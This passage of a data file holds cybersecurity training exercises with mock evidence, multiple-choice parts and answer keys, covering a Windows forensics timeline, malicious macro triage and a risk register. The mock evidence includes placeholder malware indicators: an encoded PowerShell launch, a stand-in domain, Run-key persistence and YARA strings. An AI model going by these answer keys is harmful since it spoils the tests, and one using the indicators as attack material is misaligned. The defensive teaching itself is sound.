        lesson: 5,
        prompt: "Marcus needs the mailbox back by Thursday. Which recovery steps are right? Choose all that apply.",
        options: [
          { id: "fresh", label: "Re-enable only with a fresh password and fresh MFA registration" },
          { id: "phone", label: "Confirm the handover with Jo by phone, not by email from her account" },
          { id: "watch", label: "Add alerts for the incident's indicators and watch the account closely for about 30 days" },
          { id: "write", label: "Finish the timeline and follow-ups and get the incident lead's sign-off" },
          { id: "now", label: "Re-enable it today with the old password to hit the payments deadline" },
        ],
        answer: ["fresh", "phone", "watch", "write"],
        explanation:
          "Lesson 5: return access only with fresh credentials and MFA, tell the user through a trusted channel, watch closely afterwards, and close the incident with a complete timeline and sign-off. The deadline does not change the order.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "digital-forensics-windows-artefacts",
    slug: "build-a-timeline-from-windows-artefacts",
    ticket: {
      id: "INC-4062",
      title: "Build a Timeline from Windows Artefacts",
      priority: "High",
      from: "Dana Whitfield, Incident Lead",
      request:
        "A suspicious tool was found on workstation WS-114. From the parsed artefact extracts, work out when it was dropped and run, and how it got there.",
      requirements: [
        "Use the evidence on this page: the parsed extracts from the triage collection. All times are UTC.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "brief",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: WS-114\n\nEDR flagged rclone.exe in C:\\ProgramData\\svchost32\\ on WS-114 this morning. The file's date in Explorer says 2019 so nobody thought it was new. We took a triage collection and Eric Zimmerman's parsers have produced the extracts attached. Please build the timeline and tell me what we can and cannot say.\nDana",
      },
      {
        id: "execution",
        title: "Prefetch, Amcache and ShimCache extracts",
        kind: "table",
        body:
          "Source | Entry | Detail\nPrefetch | RCLONE.EXE-9F3A21C7.pf | Run count 3, last run 02:14\nPrefetch | WSCRIPT.EXE-5C2B8E10.pf | Last run 01:42\nAmcache | C:\\ProgramData\\svchost32\\rclone.exe | SHA-1 matches a known file-transfer tool\nShimCache | C:\\ProgramData\\svchost32\\old-tool.exe | Last modified 2019, listed only (no Prefetch file exists)",
      },
      {
        id: "ntfs",
        title: "MFT and USN journal extracts",
        kind: "table",
        body:
          "Source | File | Detail\nMFT $STANDARD_INFORMATION | rclone.exe | Born 2019-04-02 09:00:00.0000000\nMFT $FILE_NAME | rclone.exe | Born 01:52\nUSN journal | rclone.exe | 01:52 FileCreate, reason: extracted from an archive\nUSN journal | rclone.exe | 02:30 FileDelete (user profile cleanup script)",
      },
      {
        id: "user",
        title: "Browser, Zone.Identifier and LNK extracts",
        kind: "table",
        body:
          "Source | Entry | Detail\nEdge history, downloads | invoice.zip | 01:41, source https://files.example.com/\nZone.Identifier | invoice.zip | ZoneId=3 (Internet), HostUrl https://files.example.com/\nLNK | invoice.pdf.js | Created 01:42, target on the Downloads folder\nUserAssist | none for rclone.exe | -",
      },
    ],
    parts: [
      {
        id: "witness",
        kind: "single",
        lesson: 1,
        prompt: "ShimCache lists old-tool.exe with a last-modified date of 2019 and there is no Prefetch file for it. What can you conclude?",
        options: [
          { id: "a", label: "The file existed on the system and was seen by Windows, but ShimCache alone does not prove it ran." },
          { id: "b", label: "The file definitely ran, in 2019." },
          { id: "c", label: "The file was never on this machine." },
          { id: "d", label: "The file is safe because its date is old." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: on modern Windows ShimCache shows a file existed and was seen, not that it ran. Treat each artefact as a witness and look for agreeing evidence.",
      },
      {
        id: "execution",
        kind: "table",
        lesson: 1,
        prompt: "Say what each artefact shows about rclone.exe.",
        columns: ["Artefact", "What it supports"],
        rows: [
          { id: "pf", label: "Prefetch RCLONE.EXE-9F3A21C7.pf, run count 3", cells: [{ id: "pf", column: "What it supports" }] },
          { id: "am", label: "Amcache entry with a SHA-1 hash", cells: [{ id: "am", column: "What it supports" }] },
          { id: "usn", label: "USN journal FileCreate at 01:52", cells: [{ id: "usn", column: "What it supports" }] },
        ],
        options: [
          { id: "ran", label: "It ran, how many times and when it last ran" },
          { id: "hash", label: "The file's hash, which can be checked against threat intelligence even if the file is deleted" },
          { id: "created", label: "When the file was created on disk and why" },
          { id: "download", label: "Which website the file came from" },
        ],
        answer: { pf: "ran", am: "hash", usn: "created" },
        explanation:
          "Lessons 1 and 3: Prefetch gives run counts and times, Amcache gives the SHA-1 that you can look up, and the USN journal logs file changes with a reason and a time.",
      },
      {
        id: "stomp",
        kind: "single",
        lesson: 3,
        prompt: "The $STANDARD_INFORMATION born date is 2019 but the $FILE_NAME born date is 01:52 today, matching the USN journal. What does this show?",
        options: [
          { id: "a", label: "A strong lead that the timestamps were altered (timestomping): the $FN values are set by the file system and are harder to fake, and the USN journal agrees with them." },
          { id: "b", label: "The file really is from 2019 and the journal is wrong." },
          { id: "c", label: "Final proof of the attacker's identity." },
          { id: "d", label: "Nothing; Explorer's date is always the reliable one." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: tools that timestomp change $SI, while $FN is changed by the file system and is harder to alter. A mismatch is a lead to check, supported here by the USN journal, and not proof by itself.",
      },
      {
        id: "chain",
        kind: "order",
        lesson: 4,
        prompt: "Put these events into the order they happened, using the extracts.",
        items: [
          { id: "run", label: "02:14 rclone.exe last run (Prefetch)" },
          { id: "download", label: "01:41 invoice.zip downloaded from files.example.com" },
          { id: "create", label: "01:52 rclone.exe created by extraction (MFT and USN)" },
          { id: "script", label: "01:42 invoice.pdf.js opened and WSCRIPT.EXE run" },
        ],
        answer: ["download", "script", "create", "run"],
        explanation:
          "Lessons 1 to 5: the browser download (01:41), the LNK and WSCRIPT Prefetch (01:42), the USN FileCreate (01:52) and the Prefetch last run (02:14) merge into one sorted timeline.",
      },
      {
        id: "source",
        kind: "single",
        lesson: 4,
        prompt: "Which artefact tells you where invoice.zip came from?",
        options: [
          { id: "a", label: "Its Zone.Identifier stream (Mark of the Web) and the browser's downloads table" },
          { id: "b", label: "The Amcache hive" },
          { id: "c", label: "The ShimCache entry" },
          { id: "d", label: "The UserAssist key" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: browsers add a Zone.Identifier stream with ZoneId=3 and often the host URL, and the downloads table in the browser history records the source URL. Check both.",
      },
      {
        id: "method",
        kind: "multi",
        lesson: 5,
        prompt: "Which are good practice when building this timeline? Choose all that apply.",
        options: [
          { id: "anchor", label: "Start from an anchor such as the 01:52 file creation and look a few minutes either side" },
          { id: "utc", label: "Keep every source in UTC and check clock drift" },
          { id: "doc", label: "Write down tools, versions and filters so another analyst can repeat it" },
          { id: "all", label: "Build the biggest possible timeline and read every row" },
          { id: "run", label: "Run rclone.exe on the evidence machine to see what it does" },
        ],
        answer: ["anchor", "utc", "doc"],
        explanation:
          "Lesson 5: the skill is filtering from an anchor, in UTC, with a documented method. Lesson 1 warns that running the suspect program on the evidence machine overwrites artefacts.",
      },
      {
        id: "claims",
        kind: "multi",
        lesson: 5,
        prompt: "What can Dana's report say with the evidence you have? Choose all that apply.",
        options: [
          { id: "dl", label: "A download from files.example.com at 01:41 is followed by a script run and the tool's creation, consistent with a phishing chain" },
          { id: "ran", label: "rclone.exe ran three times, the last at 02:14" },
          { id: "stomped", label: "The 2019 date on rclone.exe is not its true creation time" },
          { id: "stolen", label: "Data was definitely stolen" },
          { id: "who", label: "The logged-on user personally ran the tool" },
        ],
        answer: ["dl", "ran", "stomped"],
        explanation:
          "Lessons 2 and 5: say \"consistent with\" when evidence supports a theory. Prefetch shows execution, and the $SI and $FN mismatch shows the date was altered. These extracts do not show what data left the machine, and stolen credentials leave the same artefacts as the real user.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "malware-triage-and-safe-analysis",
    slug: "triage-a-suspicious-attachment",
    ticket: {
      id: "INC-4058",
      title: "Triage a Suspicious Attachment",
      priority: "High",
      from: "Tom Reyes, SOC Manager, Northwind Dental Group",
      request:
        "Mia Torres in accounts payable forwarded a suspicious invoice. Analyse it safely, decide what it is and what it does, and write up what we should block and search for. A second file from another mailbox needs a verdict as well.",
      requirements: [
        "Use the evidence on this page: Mia's message, the sample details, the strings output, the sandbox report, the second file and the draft YARA rules.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Message to the security mailbox",
        kind: "email",
        body:
          "Subject: Odd invoice, forwarded as an attachment\n\nHi SOC,\nThis arrived at 08:42 from a sender I do not know, with the subject \"Overdue invoice March\". It asks me to enable editing and content. I did not click anything and I have left the message unopened since. I forwarded it to you as an attachment. The mail system shows it also went to three other people in finance.\nThanks, Mia\n\nNote from Tom: our policy says samples are not uploaded to public services without the security lead's approval. We have an internal sandbox.",
      },
      {
        id: "sample",
        title: "Sample details (from the quarantine copy)",
        kind: "table",
        body:
          "Claimed name   invoice_march.docm\nSize           84 KB\nSHA-256        5a17c0de5a17c0de5a17c0de5a17c0de5a17c0de5a17c0de5a17c0de5a17c0de\nFirst bytes    50 4B 03 04\nThreat intel   Hash search: no results\n\nOther files seen in the same mail run (names and first bytes only)\nA  statement.pdf          first bytes 4D 5A 90 00\nB  receipt.docm           first bytes 50 4B 03 04\nC  report.pdf.exe         (not yet opened in the lab)",
      },
      {
        id: "strings",
        title: "olevba and strings output for invoice_march.docm (isolated lab VM)",
        kind: "log",
        body:
          "AutoOpen                      macro runs when the document opens\npowershell -enc <encoded command>\nfiles.update-sync.example.com\n\\AppData\\Roaming\\Sync\\svchelper.exe\nSyncHelper\nAuthor: J. Smith              (document metadata)\nApplication: Microsoft Word   (document metadata)",
      },
      {
        id: "sandbox",
        title: "Internal sandbox report for invoice_march.docm (two runs, 2 minutes each)",
        kind: "log",
        body:
          "Score: 8/10\n\nProcess tree\n  winword.exe  (opens invoice_march.docm)\n    powershell.exe  -enc <encoded command>\n\nNetwork\n  DNS lookup  files.update-sync.example.com -> 203.0.113.10\n  TCP 443     203.0.113.10\n\nFiles and registry\n  Created   C:\\Users\\sandbox\\AppData\\Roaming\\Sync\\svchelper.exe\n  Set       HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SyncHelper -> svchelper.exe\n\nATT&CK listed: T1059, T1547\nNo later-stage payload observed.",
      },
      {
        id: "second",
        title: "Second file: installer_update.exe (lab VM, internal sandbox)",
        kind: "log",
        body:
          "SHA-256   c0ffee01c0ffee01c0ffee01c0ffee01c0ffee01c0ffee01c0ffee01c0ffee01\nFormat    Windows executable (PE), 1.2 MB\nImports   2 only\nEntropy   7.8 out of 8\nStrings   no readable URLs, domains, paths or commands\n\nSandbox: score 0/10, 2-minute run, no network connections, no files created, no registry changes.",
      },
      {
        id: "yara",
        title: "Draft YARA rules for the file dropped by the macro (svchelper.exe)",
        kind: "note",
        body:
          "Strings seen in the dropped file in the lab: the mutex Global\\InvMarchSync19, the path \\AppData\\Roaming\\Sync\\svchelper.exe and the command schtasks /create.\n\nRule A: matches when the text kernel32.dll is present. No meta section.\n\nRule B: meta (author, date, description, reference to INC-4058); strings for the mutex, the path and the command; condition: the file starts with MZ and is under 2 MB and 2 of the 3 strings are present.\n\nRule C: matches only when every byte of the sample in this ticket is present in the same order. Meta section included.",
      },
    ],
    parts: [
      {
        id: "lab",
        kind: "multi",
        lesson: 1,
        prompt: "Before anything is opened, set up the analysis. Which of these are right? Choose all that apply.",
        options: [
          { id: "vm", label: "Use an isolated virtual machine with no route to the corporate network, and a clean snapshot to revert to after the sample" },
          { id: "sharing", label: "Turn off shared folders, the shared clipboard and drag-and-drop between the VM and the host" },
          { id: "network", label: "Keep networking off, or routed to a fake contained network, so the sample cannot report back to its operator" },
          { id: "archive", label: "Keep the original sample unchanged and read-only in an encrypted archive, and record who handled it and when" },
          { id: "forward", label: "Ask Mia to keep the message forwarded as an attachment rather than open the file or send it by chat" },
          { id: "laptop", label: "Look at it just quickly on an analyst laptop on the corporate network, because it is only a Word file" },
          { id: "folder", label: "Leave a shared folder open between the VM and the host so files are easy to move" },
          { id: "corp", label: "Give the VM the corporate network so it behaves like Mia's computer" },
        ],
        answer: ["vm", "sharing", "network", "archive", "forward"],
        explanation:
          "Lesson 1: a suspect file is a hazard until proven otherwise. Work in an isolated VM with a clean snapshot, no shared folders, clipboard or drag-and-drop, and networking off or contained, because a sample that reaches the internet can report back or spread. Keep the original unchanged, read-only and in an encrypted archive, and ask for the message as a forwarded attachment. Analysing quickly on a connected laptop is the first mistake the lesson warns about.",
      },
      {
        id: "filetype",
        kind: "table",
        lesson: 2,
        prompt: "The other files in the same mail run have not been opened. Using the file's real content, not its name, say what each one is.",
        columns: ["File", "What it is"],
        rows: [
          { id: "a", label: "A: statement.pdf, first bytes 4D 5A", cells: [{ id: "a", column: "What it is" }] },
          { id: "b", label: "B: receipt.docm, first bytes 50 4B", cells: [{ id: "b", column: "What it is" }] },
          { id: "c", label: "C: report.pdf.exe", cells: [{ id: "c", column: "What it is" }] },
        ],
        options: [
          { id: "exe", label: "A Windows executable (MZ) with a misleading name" },
          { id: "zip", label: "A ZIP-based container, as a macro Office document is; check it for macros" },
          { id: "double", label: "A double extension meant to hide an executable; check the real type from its content" },
          { id: "pdf", label: "A genuine PDF, because the name says so" },
          { id: "text", label: "A plain text file" },
        ],
        answer: { a: "exe", b: "zip", c: "double" },
        explanation:
          "Lesson 2: do not trust the extension. Windows executables begin with MZ (4D 5A) and ZIP-based files begin with PK (50 4B), so statement.pdf is really an executable and the .docm is a ZIP container to inspect for macros. report.pdf.exe is a double extension, which is meant to disguise the file type.",
      },
      {
        id: "reputation",
        kind: "single",
        lesson: 2,
        prompt: "The SHA-256 of invoice_march.docm returns no results in our threat intelligence. What do you do?",
        options: [
          { id: "a", label: "Record it as unknown, not clean. Do not upload the file to a public service under our policy; continue with static analysis and the internal sandbox" },
          { id: "b", label: "Treat no results as proof it is harmless and close the ticket" },
          { id: "c", label: "Upload the file to a public reputation site to get a verdict quickly" },
          { id: "d", label: "Ask Mia to open it and describe what happens" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: no result does not mean safe, because a fresh or targeted sample has no history. Uploading shares the file publicly, which may expose a targeted lure, so check policy first. Searching the hash is fine; the analysis continues in the isolated lab.",
      },
      {
        id: "strings",
        kind: "multi",
        lesson: 3,
        prompt: "Which findings from the strings and metadata should go in your notes as leads? Choose all that apply.",
        options: [
          { id: "domain", label: "files.update-sync.example.com, noted as found in the macro strings" },
          { id: "path", label: "\\AppData\\Roaming\\Sync\\svchelper.exe, a dropped file path" },
          { id: "enc", label: "powershell -enc followed by an encoded command, a strong sign to investigate further in a safe environment" },
          { id: "author", label: "Author: J. Smith, recorded as proof of who wrote the malware" },
          { id: "verdict", label: "The single URL string on its own, as a verdict that the file is malicious and nothing more is needed" },
        ],
        answer: ["domain", "path", "enc"],
        explanation:
          "Lesson 3: strings can reveal domains, paths and commands, and an encoded PowerShell command is a strong sign. Write each down with where you found it. Metadata can be forged, so treat the author as a clue, not proof, and one string is a lead, not a verdict.",
      },
      {
        id: "packed",
        kind: "single",
        lesson: 3,
        prompt: "installer_update.exe has 2 imports, entropy of 7.8 and no readable strings. What does static analysis tell you?",
        options: [
          { id: "a", label: "It looks packed. \"No suspicious strings\" is not a clean verdict; move on to the sandbox and keep it as unknown" },
          { id: "b", label: "It is clean, because no suspicious strings were found" },
          { id: "c", label: "It is malicious with high confidence, because of its entropy alone" },
          { id: "d", label: "Run it on your analyst laptop to see what it does" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a packed file often shows few imports and high entropy, and hides its strings. Stopping at \"no suspicious strings\" when the file is packed is a common mistake, and heavy packing means moving to the sandbox rather than guessing. The lesson never suggests running a suspect file outside isolation.",
      },
      {
        id: "sandbox",
        kind: "table",
        lesson: 4,
        prompt: "Read the sandbox report for invoice_march.docm. What does each observation tell you?",
        columns: ["Observation", "What it means"],
        rows: [
          { id: "tree", label: "winword.exe starts powershell.exe", cells: [{ id: "tree", column: "What it means" }] },
          { id: "run", label: "Run key SyncHelper points at svchelper.exe", cells: [{ id: "run", column: "What it means" }] },
          { id: "net", label: "DNS lookup then a connection to 203.0.113.10", cells: [{ id: "net", column: "What it means" }] },
          { id: "score", label: "Score 8/10", cells: [{ id: "score", column: "What it means" }] },
        ],
        options: [
          { id: "parent", label: "Suspicious parent and child: a classic sign of a malicious macro (T1059)" },
          { id: "persist", label: "Persistence, so it survives a restart (T1547)" },
          { id: "ioc", label: "Network indicators to record and defang" },
          { id: "start", label: "A starting point only; read the evidence behind it" },
          { id: "author", label: "Proof of who wrote it" },
        ],
        answer: { tree: "parent", run: "persist", net: "ioc", score: "start" },
        explanation:
          "Lesson 4: read the report in order. Word launching PowerShell is the classic macro sign, a Run key is persistence that maps to T1547, the DNS name and address are network indicators, and the score is only a starting point. Relying on the score alone is a mistake the lesson warns about.",
      },
      {
        id: "quiet",
        kind: "single",
        lesson: 4,
        prompt: "The sandbox report for installer_update.exe is quiet: score 0/10 after 2 minutes, nothing observed. What is the right conclusion?",
        options: [
          { id: "a", label: "Not final. The sample may wait, detect the sandbox or need specific files, so combine it with the static findings and state that the behaviour is unknown" },
          { id: "b", label: "The file is harmless, because the score is 0" },
          { id: "c", label: "Run it on an analyst laptop, because the sandbox showed nothing dangerous" },
          { id: "d", label: "Release it to the user, because the report is clean" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: sandboxes can be evaded, and a quiet report does not prove a file is harmless. Combine it with the static findings, here a packed file, and say what you could not determine. Never run a suspect file outside isolation.",
      },
      {
        id: "report",
        kind: "multi",
        lesson: 5,
        prompt: "Write up and act on invoice_march.docm. Which are right? Choose all that apply.",
        options: [
          { id: "block", label: "Add the domain and the hash to the email gateway, proxy or EDR block list, and write a detection for the macro-starts-PowerShell behaviour, not only the hash" },
          { id: "search", label: "Search the mail logs for the three other recipients and the SIEM for hosts that contacted the domain or 203[.]0[.]113[.]10" },
          { id: "iocs", label: "List the confirmed indicators defanged, each with its source and confidence, and keep facts apart from judgement" },
          { id: "unsure", label: "State what you could not determine, such as a 2-minute run and no later-stage payload observed" },
          { id: "opened", label: "Check whether anyone opened the file, and hand the case to incident response if they did" },
          { id: "raw", label: "Paste the whole raw sandbox report into the ticket in place of a conclusion" },
          { id: "all", label: "List every string found as an indicator so nothing is missed" },
          { id: "done", label: "Block the hash and close the ticket, because the hash is the indicator" },
        ],
        answer: ["block", "search", "iocs", "unsure", "opened"],
        explanation:
          "Lesson 5: a triage report says what it is, what it does, how sure you are and what to do. Block and search, and write a detection for the behaviour because the hash is trivial for an attacker to change. List indicators with source and confidence, defanged, and say what is unknown, because \"not observed\" is not \"does not exist\". Check who opened it, since a run file moves the case to incident response. Raw dumps and noisy lists are the mistakes the lesson warns about.",
      },
      {
        id: "yara",
        kind: "single",
        lesson: 6,
        prompt: "Which draft rule for the dropped file would you take forward to testing?",
        options: [
          { id: "a", label: "Rule A: one common string, kernel32.dll, with no meta" },
          { id: "b", label: "Rule B: three distinctive strings, an MZ header and size test, 2 of 3 required, with meta" },
          { id: "c", label: "Rule C: matches only the exact sample, with meta" },
          { id: "d", label: "None: a YARA rule cannot be built from triage findings" },
        ],
        answer: "b",
        explanation:
          "Lesson 6: a good rule combines several independent, distinctive features (a mutex, a path, a command and a header test) and has meta so nobody forgets why it exists. A common string matches legitimate software, and a rule that matches only the exact sample is evaded by any small change.",
      },
      {
        id: "deploy",
        kind: "order",
        lesson: 6,
        prompt: "Put the rule's test and deployment steps in order.",
        items: [
          { id: "block", label: "Move to blocking only once the false positive rate is acceptable" },
          { id: "clean", label: "Run it on a large set of clean files, where it should not match" },
          { id: "alert", label: "After review, deploy it alert-only in the scanning tool" },
          { id: "original", label: "Run it on the original sample in the isolated lab, where it must match" },
          { id: "variants", label: "Run it on related variants" },
        ],
        answer: ["original", "variants", "clean", "alert", "block"],
        explanation:
          "Lesson 6: test the rule against the original sample (it must match), then related variants, then a large set of clean files (it should not match). Deploy it in a staged way, alert-only first, and block only when the false positive rate is acceptable. Deploying without testing against clean files is a common mistake.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "risk-assessment-and-management",
    slug: "build-a-risk-register",
    ticket: {
      id: "REQ-4063",
      title: "Build a Risk Register",
      priority: "Normal",
      from: "Priya Nair, Chief Operating Officer, Northwind Dental Group",
      request:
        "The board wants our top security risks, scored, with a plan for each. Build the first version of the register from what we already know and show me how to present it.",
      requirements: [
        "Use the evidence on this page: Priya's email, the asset inventory, the findings, the scoring scale and the draft register.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Priya's email",
        kind: "email",
        body:
          "Subject: Board wants the top risks\n\nHi,\nAt the next board meeting I have to answer \"what are our biggest security risks and what are we doing about them?\" Tom keeps sending me scanner reports and I cannot tell which matter. I would like a register I can keep: each risk scored the same way, an owner, and a decision for each. Our insurer renews next quarter, so they will ask to see it too. I want to bring decisions to the board, not a wall of detail.\nThanks, Priya",
      },
      {
        id: "assets",
        title: "Asset inventory (agreed with owners)",
        kind: "table",
        body:
          "Asset                                         Owner        Value\nPatient records system (9 clinics)            Dr Hana Osei High\nImaging archive (X-rays)                      Tom Brandt   High, replacement value 300,000\nBooking and reminders (third-party service)   Lena Fox     Medium\nThree staff with domain administrator rights  Tom Brandt   High\nPublic website, 192.0.2.10 (brochure only)    Ana Cruz     Low\nLegacy FTP server, 198.51.100.20              Tom Brandt   Low\nGuest printers in waiting rooms               Lena Fox     Low",
      },
      {
        id: "findings",
        title: "What we already know",
        kind: "table",
        body:
          "F1  Scanner: 14 high findings on the public website host (192.0.2.10), a brochure site with no patient data.\nF2  Configuration review: the VPN asks for a password only. No multi-factor authentication.\nF3  Incident tickets: two staff passwords were phished last year; both were reset before any misuse. Phishing of this kind has happened about once a year.\nF4  Threat report: criminal groups that target dental and healthcare groups use ransomware. Two sister groups were hit in the last two years. Our backups have never been restored as a test.\nF5  Audit finding: the legacy FTP server (198.51.100.20) has not been used for 18 months. It only held old lab results for a handful of patients and is reachable from the internal network only.\nF6  Guest printers run old firmware. The printers are on a separate guest network.",
      },
      {
        id: "scale",
        title: "Northwind scoring scale",
        kind: "note",
        body:
          "Likelihood: 1 less than once in 10 years, 2 once in 3 to 10 years, 3 once in 1 to 3 years, 4 once or more a year, 5 more than once a month.\nImpact: 1 under an hour of disruption and no data lost, 2 a few hours at one clinic, 3 a day of disruption at one clinic or a handful of records, 4 over a day of downtime or a reportable breach, 5 all clinics stop for days.\nScore = likelihood x impact. Bands: 1 to 5 Low, 6 to 11 Medium, 12 to 19 High, 20 to 25 Critical.",
      },
      {
        id: "register",
        title: "Draft register so far",
        kind: "table",
        body:
          "ID    Risk                                                   Owner       Likelihood  Impact\nR-01  Ransomware on the file and imaging servers             Tom Brandt  (to score)  (to score)\nR-02  Stolen password used on the VPN, no MFA                Tom Brandt  (to score)  (to score)\nR-03  Legacy FTP server left running                         Tom Brandt  2           3\nR-04  Old firmware on guest printers                         Lena Fox    2           1\nImaging archive: replacement value 300,000. A breach is expected to destroy 40% of it. Tom estimates one such event every 5 years. A vendor quotes an immutable backup service for the archive at 60,000 a year.",
      },
    ],
    parts: [
      {
        id: "terms",
        kind: "table",
        lesson: 1,
        prompt: "Tom's reports and Priya's questions use the same words for different things. For each item, pick what it is.",
        columns: ["Item", "What it is"],
        rows: [
          { id: "records", label: "The patient records system", cells: [{ id: "records", column: "What it is" }] },
          { id: "crews", label: "Criminal groups that use ransomware against dental groups", cells: [{ id: "crews", column: "What it is" }] },
          { id: "nomfa", label: "The VPN asks for a password only", cells: [{ id: "nomfa", column: "What it is" }] },
          { id: "chance", label: "The chance that a stolen password is used on the VPN to read patient records, and how bad that would be", cells: [{ id: "chance", column: "What it is" }] },
          { id: "after", label: "What is left once MFA is enforced on the VPN", cells: [{ id: "after", column: "What it is" }] },
        ],
        options: [
          { id: "asset", label: "Asset" },
          { id: "threat", label: "Threat" },
          { id: "vuln", label: "Vulnerability" },
          { id: "risk", label: "Risk" },
          { id: "residual", label: "Residual risk" },
        ],
        answer: { records: "asset", crews: "threat", nomfa: "vuln", chance: "risk", after: "residual" },
        explanation:
          "Lessons 1 and 2: an asset is something of value, a threat is something that could cause harm, and a vulnerability is a weakness. Risk is the likelihood of harm combined with its impact. Residual risk is what remains after controls, and it never reaches zero. Calling a vulnerability a risk is the mistake that turns a scanner report into a supposed risk assessment.",
      },
      {
        id: "inventory",
        kind: "multi",
        lesson: 2,
        prompt: "Tom is extending the asset inventory before anything is scored. Which are right? Choose all that apply.",
        options: [
          { id: "all", label: "Include data, third-party services and people with privileged access, not only servers" },
          { id: "owner", label: "Agree each asset's High, Medium or Low value with its owner" },
          { id: "evidence", label: "Pull in existing evidence such as scan results, incident tickets and audit findings" },
          { id: "servers", label: "List only the servers, because data and people cannot be hacked" },
          { id: "secalone", label: "Let the security team set every asset's value alone, since the business would only argue" },
        ],
        answer: ["all", "owner", "evidence"],
        explanation:
          "Lesson 2: the inventory starts with assets and includes data, third-party services and people with privileged access. Asset value is agreed with the owner, not guessed by security alone, and existing evidence feeds the work. Listing only servers is the first mistake the lesson warns about.",
      },
      {
        id: "scenario",
        kind: "single",
        lesson: 2,
        prompt: "Which finding, written up for the register, is a usable risk scenario with a threat, a vulnerability and an asset?",
        options: [
          { id: "a", label: "The public website host has 14 high findings on the scanner report" },
          { id: "b", label: "Criminal groups target dental and healthcare groups with ransomware" },
          { id: "c", label: "An attacker who phishes a staff password could use the VPN, which has no MFA, to read patient records" },
          { id: "d", label: "The patient records system is High value to the business" },
        ],
        answer: "c",
        explanation:
          "Lesson 2: a usable scenario joins a threat acting on a vulnerability in an asset. Option a is a vulnerability list with no link to an asset that matters (the website holds no patient data), b is a threat alone and d is an asset alone. If one part is missing, it is not yet a risk.",
      },
      {
        id: "levels",
        kind: "table",
        lesson: 3,
        prompt: "Score the two unscored register rows (R-03 and R-04 already have their scores) against Northwind's scale and the findings. Pick a likelihood and an impact for each.",
        columns: ["Likelihood", "Impact"],
        rows: [
          {
            id: "r01",
            label: "R-01 Ransomware on the file and imaging servers (sister groups hit in two years, backups never restored, all clinics stop for days)",
            cells: [
              { id: "r01l", column: "Likelihood" },
              { id: "r01i", column: "Impact" },
            ],
          },
          {
            id: "r02",
            label: "R-02 Stolen password used on the VPN (phishing about once a year, reaches patient records, a reportable breach)",
            cells: [
              { id: "r02l", column: "Likelihood" },
              { id: "r02i", column: "Impact" },
            ],
          },
        ],
        options: [
          { id: "n1", label: "1" },
          { id: "n2", label: "2" },
          { id: "n3", label: "3" },
          { id: "n4", label: "4" },
          { id: "n5", label: "5" },
        ],
        answer: { r01l: "n3", r01i: "n5", r02l: "n4", r02i: "n4" },
        explanation:
          "Lesson 3: use the written scale so two people get the same result. Ransomware has hit peers but not Northwind, so once in 1 to 3 years (3), and all clinics stopping for days is impact 5. Phishing about once a year is likelihood 4, and a reportable breach is impact 4. Record the one-line reasoning for each score so someone can challenge it later.",
      },
      {
        id: "score",
        kind: "table",
        lesson: 3,
        prompt: "Multiply likelihood by impact for each row and pick the score and its band from the scale. Do not add the two numbers.",
        columns: ["Score", "Band"],
        rows: [
          { id: "s01", label: "R-01: likelihood 3, impact 5", cells: [{ id: "s01s", column: "Score" }, { id: "s01b", column: "Band" }] },
          { id: "s02", label: "R-02: likelihood 4, impact 4", cells: [{ id: "s02s", column: "Score" }, { id: "s02b", column: "Band" }] },
          { id: "s03", label: "R-03: likelihood 2, impact 3", cells: [{ id: "s03s", column: "Score" }, { id: "s03b", column: "Band" }] },
          { id: "s04", label: "R-04: likelihood 2, impact 1", cells: [{ id: "s04s", column: "Score" }, { id: "s04b", column: "Band" }] },
        ],
        options: [
          { id: "p2", label: "2" },
          { id: "p6", label: "6" },
          { id: "p8", label: "8" },
          { id: "p15", label: "15" },
          { id: "p16", label: "16" },
          { id: "p20", label: "20" },
          { id: "low", label: "Low" },
          { id: "medium", label: "Medium" },
          { id: "high", label: "High" },
          { id: "critical", label: "Critical" },
        ],
        answer: { s01s: "p15", s01b: "high", s02s: "p16", s02b: "high", s03s: "p6", s03b: "medium", s04s: "p2", s04b: "low" },
        explanation:
          "Lesson 3: risk = likelihood x impact, and a heat map turns the score into Low, Medium, High or Critical. 3 x 5 = 15 and 4 x 4 = 16 are both High, 2 x 3 = 6 is Medium and 2 x 1 = 2 is Low. Remember these are structured opinions, not facts, and the scale is what makes them comparable.",
      },
      {
        id: "ale",
        kind: "single",
        lesson: 3,
        prompt: "For the imaging archive, use the figures on the draft register page. What is the annualised loss expectancy (ALE), and what does it say about the 60,000 a year backup service?",
        options: [
          { id: "a", label: "SLE 120,000 x ARO 0.2 = ALE 24,000 a year; on this number alone, a 60,000 a year control is not good value" },
          { id: "b", label: "SLE 120,000, so the ALE is 120,000 and the 60,000 control clearly pays for itself" },
          { id: "c", label: "300,000 x ARO 0.2 = ALE 60,000 a year, which exactly matches the control, so buy it" },
          { id: "d", label: "SLE 120,000 x ARO 5 = ALE 600,000 a year, so the control is a bargain" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: SLE = asset value x exposure factor = 300,000 x 40% = 120,000. One event every 5 years gives an ARO of 0.2, so ALE = SLE x ARO = 24,000 a year. A control costing 60,000 a year would not be good value on that number alone. Using the asset value instead of the SLE, or an ARO of 5 instead of 0.2, are the usual slips, and the inputs are estimates, not facts.",
      },
      {
        id: "treat",
        kind: "table",
        lesson: 4,
        prompt: "Choose the treatment that fits each situation.",
        columns: ["Treatment"],
        rows: [
          { id: "mfa", label: "R-02: enforce MFA for every VPN user", cells: [{ id: "mfa", column: "Treatment" }] },
          { id: "ftp", label: "R-03: shut down and retire the legacy FTP server nobody has used for 18 months", cells: [{ id: "ftp", column: "Treatment" }] },
